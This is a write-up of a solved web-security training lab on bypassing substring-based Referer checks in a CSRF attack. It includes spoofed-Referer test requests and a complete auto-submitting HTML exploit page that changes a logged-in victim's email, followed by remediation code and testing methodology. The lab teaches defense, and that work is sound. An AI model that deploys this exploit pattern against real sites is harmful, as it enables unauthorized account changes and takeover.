# Lab: CSRF with Broken Referer Validation

**Difficulty:** Practitioner  
**Category:** Cross-Site Request Forgery (CSRF)  
**Status:** Solved
    
## 1. Vulnerability Overview

This lab demonstrates a CSRF vulnerability caused by improper Referer header validation.

The application attempts to detect and block cross-origin requests by checking the `Referer` header. However, its validation mechanism can be bypassed because it appears to check whether the trusted domain exists anywhere within the Referer URL, rather than validating the actual hostname or origin.

An attacker can exploit this weakness by placing the target application's domain inside the query string of an attacker-controlled URL.

To make the browser include the complete URL in the Referer header, the attacker can use the `unsafe-url` Referrer Policy.

As a result, the backend incorrectly accepts the cross-origin request and allows an unauthorized email change.

**Affected endpoint:**

```http
POST /my-account/change-email
```

**Affected parameter:**

```text
email
```

## 2. Initial Investigation

### Step 1: Log in and capture the request

Log in to the lab using the provided credentials:

```text
Username: wiener
Password: peter
```

Navigate to the account page and change the email address.

Capture the resulting request using Burp Suite.

Original request:

```http
POST /my-account/change-email HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Origin: https://YOUR-LAB-ID.web-security-academy.net
Referer: https://YOUR-LAB-ID.web-security-academy.net/my-account?id=wiener
Cookie: session=YOUR_SESSION_COOKIE

email=test%40gmail.com
```

### Step 2: Analyze the request

Important observations:

- The endpoint uses POST to perform an account modification.
- The request contains an authenticated session cookie.
- No CSRF token is visible in the captured request.
- Both Origin and Referer headers are present.
- The Referer header contains the application's trusted domain.

The presence of the Referer header suggests that the application may use it to identify and reject cross-origin requests.

However, the validation logic needs to be investigated further.

## 3. Referer Validation Investigation

### Step 3: Test an external Referer

Send the captured request to Burp Repeater.

Modify only the Referer header:

```http
Referer: https://attacker.com/
```

Keep the following elements unchanged:

- HTTP method and endpoint.
- Origin header.
- Session cookie.
- Content-Type.
- Request body.

Send the modified request.

**Response:**

```http
HTTP/1.1 400 Bad Request
Content-Type: application/json; charset=utf-8

"Invalid referer header"
```

### Observation

The server rejected the request because the Referer contained an unrelated external domain.

This confirms that the application performs some form of Referer validation.

However, this does not necessarily mean the validation is secure.

### Step 4: Test Referer validation using a trusted domain in the URL

The next step was to investigate whether the application validates the actual URL origin or simply searches for the trusted domain as a string.

The lab hostname was:

```text
YOUR-LAB-ID.web-security-academy.net
```

Modify the Referer header again:

```http
Referer: https://attacker.com/?YOUR-LAB-ID.web-security-academy.net
```

Send the request.

**Observed response:**

```http
HTTP/1.1 302 Found
```

Unlike the previous test, the application accepted the request.

Reload the account page to verify the result.

The email address had successfully changed.

### Additional verification

A variation using `&` instead of `?` was also tested in Burp Repeater and accepted by the application.

Both variations demonstrated that the backend was not properly validating the actual source origin.

**Important:** The `?` character starts a URL query string, whereas `&` normally separates query parameters. These characters have different URL semantics. The successful tests indicate that the backend was likely performing substring matching against the Referer value.

## 4. Vulnerable Code Analysis

The exact backend source code was not available.

However, the observed behavior is consistent with insecure validation logic similar to:

```javascript
const referer = req.headers.referer;

if (referer.includes(trustedDomain)) {
    allowRequest();
} else {
    rejectRequest();
}
```

This validation is vulnerable because `includes()` checks whether a string exists anywhere inside another string.

For example:

```text
https://attacker.com/?YOUR-LAB-ID.web-security-academy.net
```

The trusted domain exists inside the URL, but the actual hostname is still:

```text
attacker.com
```

Therefore, the request should not be trusted.

**Root cause:** The backend appears to validate the presence of the trusted domain string instead of validating the actual origin or hostname.

This is an inferred explanation based on the observed behavior, not confirmed source code.

## 5. Proof of Concept (PoC)

### Step 1: Open the Exploit Server

Navigate to the PortSwigger Exploit Server.

Place the following HTML inside the Body section.

This version includes the Referrer Policy directly inside the HTML document using a meta tag.

```html
<html>
<head>
    <meta name="referrer" content="unsafe-url">
</head>
<body>

    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email"
          method="POST">

        <input type="hidden"
               name="email"
               value="csrf-test@example.net">

    </form>

    <script>
        history.pushState(
            "",
            "",
            "/?YOUR-LAB-ID.web-security-academy.net"
        );

        document.forms[0].submit();
    </script>

</body>
</html>
```

Replace `YOUR-LAB-ID` with the actual lab hostname.

### Step 2: Understand the PoC

#### A. Referrer Policy: unsafe-url

```html
<meta name="referrer" content="unsafe-url">
```

This instructs the browser to send the complete source URL in the Referer header, including its path and query string, even for cross-origin requests.

This is important because the target domain is placed inside the exploit page's URL.

Without this policy, the browser's default policy may send only the source origin when making a cross-origin request.

Consequently, the target domain inside the query string would not appear in the Referer header.

#### B. Change the current URL using history.pushState()

```javascript
history.pushState(
    "",
    "",
    "/?YOUR-LAB-ID.web-security-academy.net"
);
```

The `pushState()` method changes the current browser URL without reloading the page.

For example, the Exploit Server URL changes from:

```text
https://YOUR-EXPLOIT-SERVER.exploit-server.net/
```

To:

```text
https://YOUR-EXPLOIT-SERVER.exploit-server.net/?YOUR-LAB-ID.web-security-academy.net
```

This places the trusted lab hostname inside the query string of the attacker's URL.

The actual hostname remains the Exploit Server domain.

#### C. Automatically submit the POST request

```javascript
document.forms[0].submit();
```

This submits the hidden form automatically when the exploit page loads.

The browser sends a cross-origin POST request to the vulnerable email-change endpoint.

#### D. Supply the email address

```html
<input type="hidden"
       name="email"
       value="csrf-test@example.net">
```

This supplies the attacker's chosen email address without requiring any user interaction.

## 6. Alternative: Set Referrer Policy Through an HTTP Response Header

The same Referrer Policy can also be configured using an HTTP response header instead of an HTML meta tag.

**HTTP Response Header:**

```http
Referrer-Policy: unsafe-url
```

In PortSwigger's Exploit Server, this can be placed in the Head section, which controls response headers.

There are therefore two ways to configure the same policy:

**Method 1: HTML Meta Tag**

```html
<head>
    <meta name="referrer" content="unsafe-url">
</head>
```

**Method 2: HTTP Response Header**

```http
Referrer-Policy: unsafe-url
```

Both instruct the browser to use the `unsafe-url` policy.

For this PoC, the meta-tag method is used directly inside the HTML.

Avoid configuring conflicting Referrer Policies in both places.

## 7. Attack Flow

The complete attack works through the following sequence:

1. The attacker creates an HTML page on the Exploit Server.
2. The page sets `Referrer-Policy` to `unsafe-url`.
3. JavaScript uses `history.pushState()` to place the trusted target domain inside the attacker's URL.
4. The victim visits the exploit page while authenticated to the vulnerable application.
5. JavaScript automatically submits a cross-origin POST request.
6. The browser sends the complete exploit page URL in the Referer header.
7. The Referer contains the target application's domain inside its query string.
8. The backend's weak substring-based validation mistakenly accepts the Referer.
9. The authenticated request is processed.
10. The victim's email address is changed without their consent.

## 8. Exploit Verification

After preparing the HTML:

1. Save the HTML in the Exploit Server Body section.
2. Click **Store**.
3. Click **View exploit** to test the exploit using your authenticated browser session.
4. Inspect the generated request using Burp Suite or browser DevTools.
5. Verify that the Referer header contains the complete exploit URL, including the target domain in the query string.
6. Reload the account page and verify whether the email address changed.
7. Return to the Exploit Server.
8. Click **Deliver exploit to victim**.
9. Confirm that the lab is marked as solved.

**Result:** The lab was successfully solved by bypassing broken Referer validation using URL manipulation and the `unsafe-url` Referrer Policy.

## 9. Impact

An attacker could exploit this vulnerability to perform unauthorized account actions on behalf of authenticated users.

Potential impacts include:

- Unauthorized email address modification.
- Account recovery manipulation.
- Unauthorized profile changes.
- Other state-changing operations protected by the same vulnerable validation mechanism.

The actual impact depends on the application's functionality and which endpoints use the same validation logic.

## 10. Remediation

Developers should implement the following protections:

### 1. Validate the Actual Origin

Do not use substring matching to validate Referer values.

Parse the URL and compare its actual origin against a strict allowlist.

Illustrative example:

```javascript
const referer = req.headers.referer;

try {
    const parsedURL = new URL(referer);

    if (parsedURL.origin !== trustedOrigin) {
        rejectRequest();
    }
} catch {
    rejectRequest();
}
```

### 2. Implement CSRF Tokens

Use unpredictable, session-bound CSRF tokens for state-changing operations.

Validate the token on the server before processing the request.

### 3. Validate Origin and Referer Properly

Use strict origin comparisons rather than checking whether the trusted domain appears somewhere in the URL.

Reject missing or untrusted origin information where the security design requires it.

### 4. Configure SameSite Cookies

Use appropriate `SameSite` cookie attributes as an additional layer of CSRF protection.

Do not rely on SameSite alone.

### 5. Apply Defense in Depth

Combine CSRF tokens, strict Origin/Referer validation, appropriate cookie settings, and server-side authorization checks.

## 11. Key Learning Points

- Referer validation can be bypassed when the backend uses substring matching.
- A trusted domain appearing inside a URL does not mean the URL belongs to that domain.
- The actual hostname and origin must be validated.
- `history.pushState()` can change the current page URL without reloading it.
- `Referrer-Policy: unsafe-url` allows the full source URL to be sent in cross-origin Referer headers.
- The browser's default Referrer Policy may remove the path and query string from cross-origin Referer headers.
- HTML meta tags and HTTP response headers can both configure Referrer Policy.
- Burp Repeater helps isolate and investigate validation behavior.
- Always verify the actual state change instead of relying only on HTTP status codes.

## 12. Real-World Testing Methodology

During an authorized penetration test or bug bounty engagement:

1. Identify state-changing endpoints.
2. Capture legitimate requests and inspect Origin, Referer, cookies, and CSRF tokens.
3. Test a request with a completely unrelated Referer.
4. Observe whether the application rejects the request.
5. Test whether placing the trusted domain inside the URL path or query string bypasses validation.
6. Determine whether the backend validates the actual hostname or performs unsafe string matching.
7. Build a browser-based PoC if the behavior indicates a bypass.
8. Verify that the browser actually sends the expected Referer value.
9. Validate the security impact using an authorized test account.
10. Document the complete investigation, bypass technique, and demonstrated impact.

**Final Takeaway:**

Referer validation must verify the actual source origin, not merely search for a trusted domain string inside the Referer URL.

In this lab, `history.pushState()` placed the target domain inside the attacker's URL, `unsafe-url` preserved the complete URL in the Referer header, and the backend's weak validation accepted the request.
